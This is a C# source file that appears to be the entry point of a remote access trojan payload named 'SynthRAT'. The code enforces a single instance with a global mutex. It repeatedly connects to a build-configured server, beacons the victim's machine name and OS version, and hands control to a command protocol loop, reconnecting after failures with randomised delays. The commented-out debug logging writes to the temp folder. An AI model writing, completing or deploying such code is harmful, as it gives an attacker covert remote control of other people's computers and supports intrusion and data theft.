using System;
using System.IO;
using System.Threading;
using System.Threading.Tasks;

namespace SynthRAT.Payload
{
    internal static class Program
    {
        private const string Host = BuildProps.ServerHost;
        private const int    Port = BuildProps.ServerPort;

        // Uncomment for debugging — writes to %TEMP%\synthrat.log
        // private static void Log(string msg)
        // {
        //     try { File.AppendAllText(Path.Combine(Path.GetTempPath(), "synthrat.log"),
        //         $"{DateTime.Now:HH:mm:ss} {msg}\n"); } catch { }
        // }

        private static async Task<int> Main(string[] args)
        {
            using var mutex = new Mutex(true, "Global\\SynthRAT_Payload", out bool isFirst);
            if (!isFirst) return 0;

            using var cts = new CancellationTokenSource();
            var rng = new Random();
            while (!cts.IsCancellationRequested)
            {
                try
                {
                    // Log($"Connecting to {Host}:{Port}");
                    using var client = new ProtocolClient(Host, Port);
                    await client.ConnectAsync(cts.Token);
                    // Log("Connected");
                    await client.SendAsync(
                        $"DEVICE|{Guid.NewGuid()}|Windows|{Environment.MachineName}|{Environment.OSVersion.VersionString}|0");
                    // Log("Device info sent");
                    await client.RunAsync(cts.Token);
                    // Log("Connection closed");
                }
                catch { /* retry */ }
                await Task.Delay(TimeSpan.FromSeconds(30 + rng.Next(0, 30)), cts.Token);
            }
            return 0;
        }
    }
}
